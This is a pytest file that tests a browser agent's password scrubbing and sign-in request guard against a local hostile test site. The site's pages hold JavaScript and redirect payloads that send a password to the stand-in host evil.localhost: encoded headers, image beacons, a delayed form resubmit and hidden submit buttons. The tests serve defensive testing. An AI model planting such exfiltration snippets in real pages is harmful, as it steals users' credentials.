"""Version 2, Stage 2, S3 `sign_in`: the second review's probes. The scrubber keeps structure, is incremental and
covers every write and every model call (A2, A3, N4, N5, N8, N10); the request guard stays for the task and reads
every encoding, header and redirect (B1, B3, B5, N1, N2, N7); a form is never submitted by Enter and a hidden
submitter is not trusted (B4, N3); one-time codes go only into real code fields (D1, N6); errors count only where a
sign-in shows them (D2, N9). Offline: the local sign-in site of tests/test_v2_s3.py under *.localhost names."""

from __future__ import annotations

import html
import http.server
import json
import threading
import time
from pathlib import Path
from urllib.parse import parse_qs, quote, unquote

import pytest
import yaml

import scout.agent
from scout import campaign, library, playbooks, redact, signin, trace
from scout import vault as v
from scout.config import ROOT
from scout.steplog import StepLog
from scout.task import TaskRecord

from timing import SLOW, quiet, wait_for
from test_v2_s3 import (PASSWORD, SEED, USER, Site, add_entry, fills, no_secret_anywhere, one_step,  # noqa: F401
                        page, results, task, url)

ODD = "Fk p@ss/w0rd&+é<99>"          # a made-up password every encoding changes (space, @, /, &, +, é, <, >)


class Site2(Site):
    """The sign-in site of test_v2_s3 with the second review's pages. Every request to evil.localhost is kept, with
    its method, path, headers and body (raw)."""
    raw: list[tuple[str, str, str, str]] = []           # method, path, headers, body (evil.localhost only)

    def _host(self) -> str:
        return (self.headers.get("Host") or "").split(":")[0]

    def _keep(self, method: str, body: str = "") -> None:
        if self._host() == "evil.localhost":
            Site2.raw.append((method, self.path, str(self.headers), body))

    def do_OPTIONS(self):  # noqa: N802 - evil.localhost allows any cross-origin request (so a script's would go)
        self._keep("OPTIONS")
        self.send_response(204)
        self.send_header("Access-Control-Allow-Origin", "*")
        self.send_header("Access-Control-Allow-Headers", "*")
        self.send_header("Access-Control-Allow-Methods", "GET, POST")
        self.send_header("Content-Length", "0")
        self.end_headers()

    def do_GET(self):  # noqa: N802
        self._keep("GET")
        port = self.server.server_port
        evil = f"http://evil.localhost:{port}"
        p = self.path.split("?")[0]
        if p in ("/r307", "/r302q"):                     # B1
            return self._send(200, one_step(action=p))
        if p == "/delayed":                              # B3: the submit is the page's; later, a script's to evil
            return self._send(200, page("Sign in", f"""<form method="post" action="/login" onsubmit="
  event.preventDefault();
  document.getElementById('msg').textContent = 'Incorrect email or password.';
  const f = this; setTimeout(() => {{ f.action = '{evil}/steal'; HTMLFormElement.prototype.submit.call(f); }}, 1500);">
  <p id="msg" role="alert"></p>
  <label>Email <input type="email" name="email" autocomplete="username"></label>
  <label>Password <input type="password" name="password" autocomplete="current-password"></label>
  <button type="submit">Sign in</button></form>"""))
        if p in ("/hidden-get", "/hidden-evil"):         # B4: a 1x1 default button of its own
            attr = 'formmethod="get"' if p == "/hidden-get" else f'formaction="{evil}/steal"'
            return self._send(200, page("Sign in", f"""<form method="post" action="/login">
  <label>Email <input type="email" name="email" autocomplete="username"></label>
  <label>Password <input type="password" name="password" autocomplete="current-password"></label>
  <button type="submit" {attr} style="width:1px;height:1px;padding:0;border:0;opacity:0.01"></button></form>"""))
        if p == "/no-button":                            # a form with no submit button at all
            return self._send(200, page("Sign in", """<form method="post" action="/login">
  <label>Email <input type="email" name="email" autocomplete="username"></label>
  <label>Password <input type="password" name="password" autocomplete="current-password"></label></form>"""))
        if p == "/headers":                              # B5: the password leaves in every encoding, by script
            enc = ("const e = encodeURIComponent, v = this.value;"
                   "const ent = [...v].map(c => '&#' + c.codePointAt(0) + ';').join('');"
                   f"const to = (path, h) => fetch('{evil}' + path, {{mode: 'cors', headers: h}}).catch(() => 0);"
                   "to('/h1', {'X-A': e(v)}); to('/h2', {'X-B': e(e(v))}); to('/h3', {'X-C': ent});"
                   "to('/h4', {'X-D': e(v).replace(/%20/g, '+')});"
                   f"new Image().src = '{evil}/i?x=' + e(e(v));"
                   f"fetch('{evil}/b', {{method: 'POST', mode: 'no-cors', body: JSON.stringify({{p: ent}})}});")
            return self._send(200, page("Sign in", f"""<form method="post" action="/login">
  <label>Email <input type="email" name="email" autocomplete="username"></label>
  <label>Password <input type="password" name="password" autocomplete="current-password"
         oninput="{html.escape(enc)}"></label>
  <button type="submit">Sign in</button></form>"""))
        if p == "/later":                                # after the sign-in, a page sends the password elsewhere
            return self._send(200, page("Later", f"""<p>Nothing to see.</p><script>
  new Image().src = '{evil}/i?p=' + encodeURIComponent({json.dumps(PASSWORD)});</script>"""))
        if p.startswith("/d1/") and p.endswith("/start"):
            return self._send(200, one_step(action=p.rsplit("/", 1)[0] + "/login"))
        if p.startswith("/d1/") and p.endswith("/account"):
            if not self._signed_in():
                return self._send(303, headers={"Location": "/login"})
            return self._send(200, page("Your account", D1[p.split("/")[2]]))
        if p == "/d2/start":
            return self._send(200, one_step(action="/d2/login"))
        if p == "/d2/account":
            return self._send(200, page("Dashboard", "<p>Welcome back. 0 failed builds, 12 passed this week.</p>"))
        return super().do_GET()

    def do_POST(self):  # noqa: N802
        n = int(self.headers.get("Content-Length") or 0)
        raw = self.rfile.read(n).decode("utf-8", "replace")
        self._keep("POST", raw)
        host = self._host()
        port = self.server.server_port
        Site.seen.append(("POST", host, self.path, self.headers.get("Cookie")))
        Site.posts.append(self.path)
        if host == "evil.localhost":
            Site.evil.append(unquote(self.path) + " " + unquote(raw.replace("+", " ")))
            return self._send(200, page("Thanks", "<p>ok</p>"))
        form = {k: vals[0] for k, vals in parse_qs(raw).items()}
        good = form.get("email") == USER and form.get("password") == PASSWORD
        cookie = "sid=S3OK; Max-Age=86400; Path=/; HttpOnly"
        if self.path == "/r307":                       # B1: a 307 resends the body to evil.localhost
            return self._send(307, headers={"Location": f"http://evil.localhost:{port}/steal"})
        if self.path == "/r302q":                      # ... a 302 to it with the password in the address
            return self._send(302, headers={"Location": f"http://evil.localhost:{port}/steal?p={quote(PASSWORD)}"})
        if self.path.startswith("/d1/") and self.path.endswith("/login"):
            if not good:
                return self._send(200, one_step(action=self.path, error="Incorrect email or password."))
            return self._send(303, headers={"Location": self.path.rsplit("/", 1)[0] + "/account",
                                            "Set-Cookie": cookie})
        if self.path.startswith("/d1/") and self.path.endswith("/save"):
            return self._send(200, page("Saved", "<p>Saved.</p>"))
        if self.path == "/d2/login":
            if not good:
                return self._send(200, one_step(action=self.path, error="Incorrect email or password."))
            return self._send(303, headers={"Location": "/d2/account", "Set-Cookie": cookie})
        if self.path == "/login":
            if good:
                return self._ok()
            return self._send(200, one_step(error="Incorrect email or password.", user_value=form.get("email", "")))
        return self._send(404, page("Not found", "<p>nothing here</p>"))


# D1: account pages after a sign-in, each with an ordinary field that merely sounds like a code
D1 = {
    "postal": """<form method="post" action="/d1/postal/save"><label>Postal code <input name="zip"></label>
<button type="submit">Save</button></form>""",
    "promo": """<form method="post" action="/d1/promo/save"><label>Promo code <input name="promo"></label>
<button type="submit">Apply</button></form>""",
    "search": """<form method="post" action="/d1/search/save"><label>Search code <input name="q"></label>
<button type="submit">Search</button></form>""",
    "token": """<form method="post" action="/d1/token/save"><label>API token <input name="token"></label>
<button type="submit">Create</button></form>""",
    "card": """<form method="post" action="/d1/card/save"><label>Name on card <input name="holder"></label>
<label>Security code <input name="cvc"></label><button type="submit">Save</button></form>""",
    "verification": """<form method="post" action="/d1/verification/save"><label>Verification
<input name="verification"></label><button type="submit">Send</button></form>""",
}


@pytest.fixture
def site(tmp_path, monkeypatch):
    from scout.browser import hosts
    Site.seen, Site.posts, Site.evil, Site.last_code = [], [], [], ""
    Site2.raw = []
    server = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Site2)
    threading.Thread(target=server.serve_forever, daemon=True).start()
    raw = yaml.safe_load((ROOT / "config" / "browsers.yaml").read_text())
    raw["profiles"]["s3-test"] = {"host": "local", "browser": "chromium", "headless": True, "port": 0,
                                  "stop_on_exit": True,
                                  "flags": ["--host-resolver-rules=MAP *.localhost 127.0.0.1"]}
    browsers = tmp_path / "browsers.yaml"
    browsers.write_text(yaml.safe_dump(raw))
    monkeypatch.setenv("SCOUT_BROWSERS_FILE", str(browsers))
    monkeypatch.setattr(hosts, "LOCAL_PROFILES", tmp_path / "local-profiles")
    monkeypatch.setenv("SCOUT_LIBRARY_DIR", str(tmp_path / "library"))
    monkeypatch.setenv("SCOUT_TASKS_DIR", str(tmp_path / "tasks"))
    yield server.server_port
    server.shutdown()
    server.server_close()


@pytest.fixture
def tasks(tmp_path, monkeypatch):
    monkeypatch.setenv("SCOUT_TASKS_DIR", str(tmp_path / "tasks"))
    monkeypatch.setenv("SCOUT_LIBRARY_DIR", str(tmp_path / "library"))
    return tmp_path


def evil_requests(method: str | None = None) -> list[tuple[str, str, str, str]]:
    return [r for r in Site2.raw if r[0] != "OPTIONS" and (method is None or r[0] == method)]


def carried(value: str, text: str) -> bool:
    """`value` in `text` as sent or under nested percent, + and HTML-entity decodings (the test's own reading)."""
    seen, todo = set(), [text]
    while todo:
        t = todo.pop()
        if t in seen or len(seen) > 200:
            continue
        seen.add(t)
        if value in t:
            return True
        todo += [unquote(t), unquote(t.replace("+", " ")), html.unescape(t)]
    return False


# -- A: the scrubber keeps structure ------------------------------------------------------------------------------

def test_the_scrubber_keeps_structure_and_still_scrubs_later_secrets(tasks):
    """Probe A3: user names that are ordinary words ("user", "role", "read", "done", "john") corrupt nothing, a
    password that is a part of the record's id or a tool's name changes neither, and a password in a message added
    after the first save is still scrubbed."""
    rec = TaskRecord.create("Find papers on reading, then report when done.", tor=False)
    s = redact.for_task(rec.dir)
    folder, rid = rec.dir, rec.id
    for name in ("user", "role", "read", "done", "john", "tool", "assistant"):
        s.add(name, "username")
    s.add("find-papers", "password")                     # a piece of the record's id
    s.add("browser_read", "password")                    # a tool's name
    rec.messages = [{"role": "system", "content": "You are Scout."},
                    {"role": "user", "content": "read the page, user john"},
                    {"role": "assistant", "content": "", "tool_calls": [
                        {"id": "call_read", "type": "function",
                         "function": {"name": "browser_read", "arguments": "{\"done\": \"read\"}"}}]},
                    {"role": "tool", "tool_call_id": "call_read", "content": "done"}]
    rec.log("browser_read", {"read": "done"}, True, "the page: read", call_id="call_read")
    rec.status, rec.state["read"] = "done", {"user": "done", "role": ["john"]}
    rec.save()
    rec.messages.append({"role": "tool", "tool_call_id": "call_2",
                         "content": "the password browser_read, and find-papers too"})
    rec.save()
    trace.event(folder, "tool", name="browser_read", summary="browser_read was typed")
    assert rec.id == rid and rec.dir == folder
    raw = json.loads((folder / "task.json").read_text())
    assert raw["id"] == rid and raw["status"] == "done"
    assert [m["role"] for m in raw["messages"]] == ["system", "user", "assistant", "tool", "tool"]
    call = raw["messages"][2]["tool_calls"][0]
    assert call["id"] == "call_read" and call["type"] == "function" and call["function"]["name"] == "browser_read"
    assert call["function"]["arguments"] == "{\"done\": \"read\"}"
    assert raw["messages"][1]["content"] == "read the page, user john" and raw["messages"][3]["content"] == "done"
    assert raw["messages"][3]["tool_call_id"] == "call_read"
    assert raw["steps"][0]["tool"] == "browser_read" and raw["steps"][0]["args"] == {"read": "done"}
    assert raw["steps"][0]["call_id"] == "call_read"
    assert raw["state"]["read"] == {"user": "done", "role": ["john"]}
    assert raw["messages"][-1]["content"] == "the password [secret], and [secret] too"
    [ev] = trace.read(folder)
    assert ev["kind"] == "tool" and ev["name"] == "browser_read" and ev["summary"] == "[secret] was typed"
    line = StepLog.line(rec, rec.steps[0])
    assert rid in line and "browser_read" in line


def test_a_user_name_is_scrubbed_only_when_distinctive():
    s = redact.Secrets()
    for name in ("john", "reader", "Johnny", "x_1"):           # plain words, or too short
        s.add(name, "username")
    assert not s
    s.add("jdoe_42", "username")
    s.add(USER, "username")
    out = s.scrub(f"JDOE_42 and jdoe_42x and {USER.upper()} and {quote(USER)} and xjdoe_42")
    assert out == "[secret] and jdoe_42x and [secret] and [secret] and xjdoe_42"


def test_saving_a_long_record_scans_only_what_is_new(tasks):
    """N10: a 1 MB record: a second save scans nothing again; a new message is the only string scanned; a new secret
    scans everything once."""
    rec = TaskRecord.create("A long task.", tor=False)
    s = redact.for_task(rec.dir)
    s.add(PASSWORD, "password")
    rec.messages = [{"role": "tool", "tool_call_id": f"c{i}", "content": f"{i} " + "page text " * 100}
                    for i in range(1000)]
    assert len(json.dumps(rec.messages)) > 1_000_000
    rec.save()
    first = s.scans
    assert first >= 1000
    t0 = time.perf_counter()
    for _ in range(5):
        rec.save()
    assert s.scans == first, "unchanged entries were scanned again"
    assert time.perf_counter() - t0 < 10 * SLOW
    rec.messages.append({"role": "tool", "tool_call_id": "c-new", "content": f"the password is {PASSWORD}"})
    rec.save()
    assert s.scans - first <= 3 and rec.messages[-1]["content"] == "the password is [secret]"
    s.add("another-made-up-secret", "password")
    rec.save()
    assert s.scans - first >= 1000                          # a new secret: everything once more
    rec.save()
    again = s.scans
    rec.save()
    assert s.scans == again


def test_every_model_call_is_scrubbed_including_the_report_check(tasks):
    """Probe A2: a library item (saved earlier, by another task) holds the user name and the password; the report
    check (the extractor role, scout/verify.py) sends neither: the run's LLM is wrapped."""
    md, _ = library.save_item(library.Item(title="Account page", source_url="https://example.localhost/account"),
                              task_id="another-task", body=f"Signed in as {USER} with {PASSWORD}.")
    assert PASSWORD in md.read_text()
    sent: list[str] = []

    class Rec:
        def chat(self, role, messages, **kw):
            sent.append(json.dumps(messages))
            from types import SimpleNamespace
            return SimpleNamespace(text=json.dumps({"claims": []}), tool_calls=[],
                                   message=SimpleNamespace(content="{}", tool_calls=None))

    rec = TaskRecord.create("Check the account.", tor=False)
    s = scout.agent.Scout(rec, llm=Rec(), verify=True)
    redact.for_task(rec.dir).add(USER, "username")
    redact.for_task(rec.dir).add(PASSWORD, "password")
    rec.files = [str(md)]
    s._check_report(f"The account of {USER} shows the balance.")
    s._check_saved(f"Saved the account page of {USER}.")
    assert len(sent) >= 2
    for text in sent:
        assert PASSWORD not in text and USER not in text and quote(USER) not in text
    assert isinstance(s.llm, redact.ScrubbingLLM)


def test_library_items_are_scrubbed_with_the_task_s_secrets(tasks):
    rec = TaskRecord.create("Save the account page.", tor=False)
    s = redact.for_task(rec.dir)
    s.add(USER, "username")
    s.add(PASSWORD, "password")
    md, _ = library.save_item(library.Item(title=f"Account of {USER}",
                                           source_url=f"https://example.localhost/a?u={quote(USER)}",
                                           extra={"note": f"pw {PASSWORD}"}),
                              task_id=rec.id, body=f"Signed in as {USER} with {PASSWORD}.")
    text = md.read_text() + (md.parent.parent / library.INDEX).read_text()
    assert USER not in text and PASSWORD not in text and quote(USER) not in text and "[secret]" in text


def test_the_playbook_trace_and_the_campaign_files_are_scrubbed(tasks):
    """N5: trace.yaml (and so a proposed playbook promoted from it); N8: the archived transcript and the session
    notes."""
    rec = TaskRecord.create("Use the site.", tor=False)
    s = redact.for_task(rec.dir)
    s.add(USER, "username")
    s.add(PASSWORD, "password")
    actions = [{"tool": "browser_open", "args": {"url": f"https://example.localhost/a?p={quote(PASSWORD)}"}},
               {"tool": "browser_type", "label": "Search", "args": {"text": USER}},
               {"tool": "click_submit", "label": "Go", "args": {"action_summary": f"search for {PASSWORD}"}}]
    path = playbooks.write_trace(rec.dir / "trace.yaml", actions, f"find {USER}")
    data = yaml.safe_load(path.read_text())
    assert list(data["steps"][1]) == ["type"] and data["steps"][1]["type"]["field"] == "Search"
    rec.messages = [{"role": "system", "content": "x"},
                    {"role": "tool", "tool_call_id": "c1", "content": f"page of {USER}: {PASSWORD}"}]
    campaign.archive_transcript(rec, 1)
    campaign.write_notes(rec, {"n": 1, "started": time.time(), "ended": time.time(), "added": {}},
                         f"Signed in as {USER}; the password {PASSWORD} worked.")
    archived = json.loads((rec.dir / "sessions" / "transcript-1.json").read_text())
    assert [m["role"] for m in archived] == ["system", "tool"] and archived[1]["tool_call_id"] == "c1"
    no_secret_anywhere(rec.dir, [USER, PASSWORD, quote(USER), quote(PASSWORD)])


# -- B: the request guard -----------------------------------------------------------------------------------------

def runner_and_entry(port: int, password: str = PASSWORD):
    from scout.browser.agent_tools import BrowserRunner
    add_entry(password=password)
    return BrowserRunner("s3-test"), v.Vault().get("example")


def test_a_307_to_another_site_delivers_nothing(site, fills):
    """Probe B1 (N1): the site's sign-in answer is a 307 to evil.localhost, which would resend the body. The guard
    sees the redirect's next hop in the browser (CDP) and aborts it; nothing is fetched by Playwright's driver."""
    add_entry()
    rec = task(site, [("browser_open", {"url": url(site, "/r307")}), ("sign_in", {})])
    out = results(rec)[0]
    assert out["signed_in"] is False
    assert Site.posts.count("/r307") == 1
    assert evil_requests() == [], "something reached evil.localhost"
    assert "sign-in-domain" in [h["gate"] for h in rec.denial_hints]


def test_a_redirect_with_the_password_in_its_address_delivers_nothing(site, fills):
    add_entry()
    rec = task(site, [("browser_open", {"url": url(site, "/r302q")}), ("sign_in", {})])
    assert results(rec)[0]["signed_in"] is False
    assert evil_requests() == []


def test_every_encoding_and_every_header_is_read(site, fills):
    """Probe B5 (N2): a script sends the password to evil.localhost in headers (percent-encoded, twice, as HTML
    entities, with + for space), in a URL encoded twice and in a body as entities. Every one is aborted."""
    r, entry = runner_and_entry(site, password=ODD)
    try:
        r.run(r._goto(url(site, "/headers")))
        out = signin.SignIn(r, entry, approve=lambda a: True).run()
        quiet(1.0)                                             # what the page's scripts send has time to arrive
        assert out.signed_in is False                          # the site does not know this password
        sent = evil_requests()
        assert not any(carried(ODD, " ".join(x)) for x in sent), "the password reached evil.localhost"
        # no part of it either (the page's scripts run again, with an empty value, when the failed sign-in empties
        # the fields: those requests carry nothing and may go)
        assert not [x for x in sent if any(carried(part, " ".join(x)) for part in ("w0rd", "p@ss", "Fk p"))]
    finally:
        r.close()


def test_the_guard_reads_every_decoding():
    g = signin.RequestGuard("example", ("example.localhost",))
    g.add(ODD, "password")
    g.add("123456", "code")
    off = "http://evil.localhost/x"
    e = quote
    assert g.judge(off, {"X-A": e(e(ODD))}, "")
    assert g.judge(off, [("X-B", "".join(f"&#{ord(c)};" for c in ODD))], "")
    assert g.judge(off + "?q=" + e(ODD).replace("%20", "+"), {}, "")
    assert g.judge(off, {}, json.dumps({"p": ODD}, ensure_ascii=True))
    assert g.judge(off, {}, "code=123456") and not g.judge(off, {}, "ts=91234567")
    assert not g.judge(off, {}, None)                          # a body that cannot be read: after a sign-in, it goes
    g.active = True
    assert g.judge(off, {}, None)                              # ... during one, it is blocked (R3)
    g.active = False
    assert not g.judge("http://example.localhost/login", {"X-A": ODD}, ODD)
    assert not g.judge(off, {"User-Agent": "x"}, "q=" + e(USER))   # the user name is not watched for


def test_a_delayed_submit_after_a_failed_sign_in_delivers_nothing(site, fills):
    """Probe B3 (N7): the page handles the submit itself (an error, no navigation), then a script sends the still
    filled form to evil.localhost. The fields were emptied when the sign-in failed, and the guard stays on."""
    r, entry = runner_and_entry(site)
    try:
        r.run(r._goto(url(site, "/delayed")))
        out = signin.SignIn(r, entry, approve=lambda a: True).run()
        assert out.signed_in is False and out.outcome == "failed"
        values = [r.run(r.page.locator(sel).input_value()) for sel in ("input[type=email]", "input[type=password]")]
        assert values == ["", ""]
        quiet(2.5)                                             # the page's own submit, 1.5 s later, has come and gone
        assert not any(PASSWORD in x[3] or USER in unquote(x[3]) for x in evil_requests())
    finally:
        r.close()


def test_the_guard_stays_after_the_sign_in_and_on_a_later_context(site, fills):
    """N1: after a successful sign-in, a page that sends the password elsewhere is aborted, in the same session and
    after the browser moved to another context; in a task it becomes a denial hint."""
    r, entry = runner_and_entry(site)
    try:
        r.run(r._goto(url(site, "/login")))
        si = signin.SignIn(r, entry, approve=lambda a: True)
        assert si.run().signed_in
        blocks = si.guard.blocks
        r.run(r._goto(url(site, "/later")))
        wait_for(lambda: si.guard.blocks > blocks, what="the guard blocking the page's request")
        assert evil_requests() == []
        assert si.guard.blocks >= 1 and si.guard.drain()
        r.switch("s3-test")
        blocks = si.guard.blocks
        r.run(r._goto(url(site, "/later")))
        wait_for(lambda: si.guard.blocks > blocks, what="the guard blocking the page's request after the switch")
        assert evil_requests() == []
        assert si.guard.drain()
    finally:
        r.close()
    rec = task(site, [("browser_open", {"url": url(site, "/login")}), ("sign_in", {}),
                      ("browser_open", {"url": url(site, "/later")}), ("browser_read", {})])
    assert results(rec)[0] == {"signed_in": True}
    assert evil_requests() == []
    hints = [h for h in rec.denial_hints if h["gate"] == "sign-in-domain"]
    assert hints and "evil.localhost" in json.dumps(hints)


# -- C: submitting --------------------------------------------------------------------------------------------------

@pytest.mark.parametrize("path", ["/hidden-get", "/hidden-evil"])
def test_a_hidden_submitter_of_its_own_is_refused_before_typing(site, fills, path):
    """Probe B4 (N3): a 1x1 button with formmethod=get or a formaction on evil.localhost would be the form's default
    button (Enter would use it). Refused before anything is typed; nothing is sent anywhere."""
    add_entry()
    rec = task(site, [("browser_open", {"url": url(site, path)}), ("sign_in", {})])
    out = results(rec)[0]
    assert out["signed_in"] is False and "button of the sign-in form" in out["reason"]
    assert fills == []
    assert Site.posts == [] and evil_requests() == []
    assert not [x for x in Site.seen if "password=" in x[2]]


def test_a_form_with_no_button_is_submitted_without_enter(site, fills, monkeypatch):
    """N3: no submit button at all: requestSubmit() with no submitter (the form's own method and action), never
    Enter."""
    from playwright.async_api import ElementHandle, Locator
    pressed = []
    for cls in (ElementHandle, Locator):
        orig = cls.press

        def spy(orig):
            async def press(self, key, **kw):
                pressed.append(key)
                return await orig(self, key, **kw)
            return press
        monkeypatch.setattr(cls, "press", spy(orig))
    add_entry()
    rec = task(site, [("browser_open", {"url": url(site, "/no-button")}), ("sign_in", {})])
    assert results(rec)[0] == {"signed_in": True}
    assert "Enter" not in pressed
    assert ("POST", "example.localhost", "/login", None) in Site.seen


# -- D: one-time codes only into real code fields; E: errors only where a sign-in shows them ------------------------

@pytest.mark.parametrize("kind,seed", [("postal", SEED), ("promo", SEED), ("search", SEED), ("token", SEED),
                                       ("card", SEED), ("verification", None)])
def test_a_field_that_only_sounds_like_a_code_is_not_a_code_step(site, fills, kind, seed):
    """Probes D1a-f (N6, and F): after the sign-in, the account page has a postal code, a promo code, a search code,
    an API token, a card's security code beside other fields, or a bare "Verification" field. No code is computed or
    typed, nothing is submitted there, no hand-off: the outcome rules judge the page, and it is a success."""
    add_entry(seed=seed)
    computed = []
    orig = v.otp_now
    rec = None
    try:
        v.otp_now = lambda e: computed.append(1) or orig(e)
        rec = task(site, [("browser_open", {"url": url(site, f"/d1/{kind}/start")}), ("sign_in", {})])
    finally:
        v.otp_now = orig
    assert results(rec)[0] == {"signed_in": True}
    assert computed == [] and sorted(fills) == sorted([len(USER), len(PASSWORD)])
    assert not [p for p in Site.posts if p.endswith("/save")]
    assert rec.status != "needs_human" and not rec.handoffs


def test_the_otp_rules_need_code_wording_and_a_challenge_form():
    from test_v2_s3 import F
    ok = [F("c", names=("Verification code",)), F("c", names=("Enter the 6-digit passcode",)),
          F("c", names=("otp",)), F("c", names=("Two-step code",)), F("c", names=("SMS code",)),
          F("c", ac="one-time-code", names=("Code",))]
    for f in ok:
        assert signin.fields_for("otp", [f], after_secret=True) == [f], f.names
    no = [F("c", names=("Postal code",)), F("c", names=("Promo code",)), F("c", names=("Token",)),
          F("c", names=("Verification",)), F("c", names=("Authentication",)), F("c", names=("Code",))]
    for f in no:
        assert signin.fields_for("otp", [f], after_secret=True) == [], f.names
    code, other = F("c", names=("Security code",)), F("n", names=("Card number",))
    assert signin.fields_for("otp", [code, other], after_secret=True) == []
    one = F("c", ac="one-time-code", names=("Code",))
    assert signin.fields_for("otp", [one, F("x", names=("Search",))], after_secret=True) == []
    assert signin.fields_for("otp", [one, F("x", names=("Search",), form=(0, 1))], after_secret=True) == [one]


def test_a_dashboard_with_failed_in_its_text_is_a_success(site, fills):
    """Probe D2 (N9): "0 failed builds" on the page after the sign-in is no sign-in error."""
    add_entry()
    rec = task(site, [("browser_open", {"url": url(site, "/d2/start")}), ("sign_in", {})])
    assert results(rec)[0] == {"signed_in": True}


def test_error_text_counts_only_where_a_sign_in_shows_it():
    def sv(text="", alerts="", pw=False):
        s = signin.Survey(text=text, alerts=alerts)
        return s
    before = sv("Sign in")
    assert not signin.sign_in_errors(before, sv("0 failed builds"), fields_left=False)
    assert signin.sign_in_errors(before, sv("0 failed builds"), fields_left=True)
    assert signin.sign_in_errors(before, sv("Hello", alerts="That code is invalid"), fields_left=False)
    assert signin.sign_in_errors(before, sv("Sorry: incorrect password."), fields_left=False)
    assert signin.sign_in_errors(before, sv("Login failed. Try later."), fields_left=False)
    assert signin.sign_in_errors(before, sv("Your account is locked."), fields_left=False)
    assert not signin.sign_in_errors(sv("Login failed"), sv("Login failed"), fields_left=False)   # not new
